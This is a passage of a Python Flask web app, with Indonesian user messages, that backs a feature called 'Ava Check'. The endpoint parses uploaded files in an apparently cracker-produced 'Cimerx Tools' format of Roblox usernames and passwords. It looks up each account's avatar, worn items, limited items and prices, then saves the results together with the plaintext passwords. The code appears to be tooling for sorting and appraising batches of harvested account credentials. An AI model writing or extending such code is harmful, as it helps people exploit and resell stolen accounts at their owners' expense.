@app.route("/api/ava-check", methods=["POST"])
@login_required
def api_ava_check():
    _code_entry = _load_codes().get(session.get("code", "").upper(), {})
    if not _has_nontrue_access(session.get("username", ""), _code_entry):
        return jsonify({"error": "Fitur Ava Check belum diaktifkan untuk akunmu. Hubungi admin untuk mengaktifkan."}), 403
    text = ""
    f = request.files.get("file")
    if f:
        text = f.read().decode("utf-8", errors="ignore")
    else:
        text = request.form.get("text", "")

    text = text.strip()
    if not text:
        return jsonify({"error": "Tidak ada data"}), 400

    if "cimerx" not in text.lower() and "likali" not in text.lower() and "ceker ayam" not in text.lower():
        return jsonify({"error": "Format tidak dikenali. Hanya mendukung format Cimerx Tools 🐔"}), 400

    entries = _parse_cimerx_entries(text)
    if not entries:
        return jsonify({"error": "Tidak ada entry yang bisa dibaca dari file ini"}), 400

    # Build ordered list of (account_num, username, password)
    acc_list = []
    for i, e in enumerate(entries, start=1):
        usn = e.get("USN", "").strip()
        if not usn:
            continue
        # _num like "#5" → extract number, else use sequential
        raw_num = e.get("_num", "")
        m_num   = re.search(r'\d+', raw_num)
        num     = int(m_num.group()) if m_num else i
        acc_list.append({"num": num, "username": usn, "password": e.get("PW", "")})

    if not acc_list:
        return jsonify({"error": "Tidak ada username ditemukan di file"}), 400

    results  = []
    res_lock = threading.Lock()

    def _process(acc):
        username = acc["username"]
        password = acc["password"]
        acc_num  = acc["num"]

        user_id, display_name, acc_name = _rbx_resolve_username(username)
        if not user_id:
            with res_lock:
                results.append({"username": username, "password": password,
                                 "acc_num": acc_num, "error": "User tidak ditemukan"})
            return

        avatar_url = _rbx_avatar_thumbnail(user_id)
        avatar_2d  = _rbx_bust_thumbnail(user_id)
        raw_assets = _rbx_avatar_assets(user_id)

        # Split animations from wearable items
        anim_kw     = ("animation", "emote")
        wearing_raw = [a for a in raw_assets
                       if not any(k in a.get("assetType", {}).get("name", "").lower() for k in anim_kw)]
        anim_raw    = [a for a in raw_assets
                       if any(k in a.get("assetType", {}).get("name", "").lower() for k in anim_kw)]

        all_ids = [a["id"] for a in raw_assets]
        prices  = _rbx_prices_batch(all_ids)
        thumbs  = _rbx_asset_thumbnails(all_ids)

        def _build(asset):
            aid  = asset["id"]
            pi   = prices.get(aid, {})
            return {
                "id":      aid,
                "name":    asset.get("name") or f"Asset {aid}",
                "type":    asset.get("assetType", {}).get("name", ""),
                "price":   pi.get("price"),
                "limited": pi.get("limited", False),
                "unique":  pi.get("unique", False),
                "thumb":   thumbs.get(aid, ""),
            }

        with res_lock:
            results.append({
                "username":     username,
                "password":     password,
                "acc_num":      acc_num,
                "display_name": display_name or username,
                "acc_name":     acc_name or username,
                "user_id":      user_id,
                "avatar_url":   avatar_url,
                "avatar_2d":    avatar_2d,
                "items":        [_build(a) for a in wearing_raw],
                "animations":   [_build(a) for a in anim_raw],
            })

    with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
        futs = [ex.submit(_process, a) for a in acc_list]
        concurrent.futures.wait(futs, timeout=180)

    order = {a["username"]: a["num"] for a in acc_list}
    results.sort(key=lambda x: order.get(x["username"], 999))

    job_id = str(uuid.uuid4())[:8]
    ts     = datetime.now().strftime("%d/%m/%Y %H:%M")
    code   = session.get("code", "")
    _save_ava_job(code, job_id, results, len(results))

    return jsonify({"job_id": job_id, "ts": ts, "results": results, "total": len(results)})


@app.route("/api/ava-jobs")
@login_required
def api_ava_jobs():
    code = session.get("code", "")
    with _saved_ava_jobs_lock:
        data = _load_ava_jobs()
    history = data.get(code, [])
    return jsonify([{"job_id": h["job_id"], "ts": h["ts"], "total": h["total"]} for h in history])


@app.route("/api/ava-job/<job_id>")
@login_required
def api_ava_job_load(job_id):
    code = session.get("code", "")
    with _saved_ava_jobs_lock:
        data = _load_ava_jobs()
    for h in data.get(code, []):
        if h["job_id"] == job_id:
            return jsonify(h)
    return jsonify({"error": "Tidak ditemukan"}), 404


@socketio.on("connect")
def on_connect():
    code = session.get("code")
    if code:
        join_room(code)   # biar admin bisa push event (ganti lagu, dll) ke user ini spesifik
    socketio.emit("connected", {"status": "ok"})


@socketio.on("dp_now_playing")
def on_dp_now_playing(data):
    """Client (dashboard) lapor lagu apa yang lagi diputer — dipakai admin panel buat nampilin
    'Now Playing' per user, bukan buat kontrol dua arah (itu lewat REST /api/admin/force-song)."""
    code = session.get("code")
    if not code:
        return
    data = data or {}
    with _now_playing_lock:
        _now_playing[code] = {
            "song": data.get("song"),
            "playing": bool(data.get("playing")),
            "ts": time.time(),
        }


if __name__ == "__main__":
    _preload_activity_log()
    start_discord_monitor()
    start_uptime_monitor()
    print("🌐 Buka: http://localhost:5020")
    socketio.run(app, host="0.0.0.0", port=5020, debug=False, allow_unsafe_werkzeug=True)
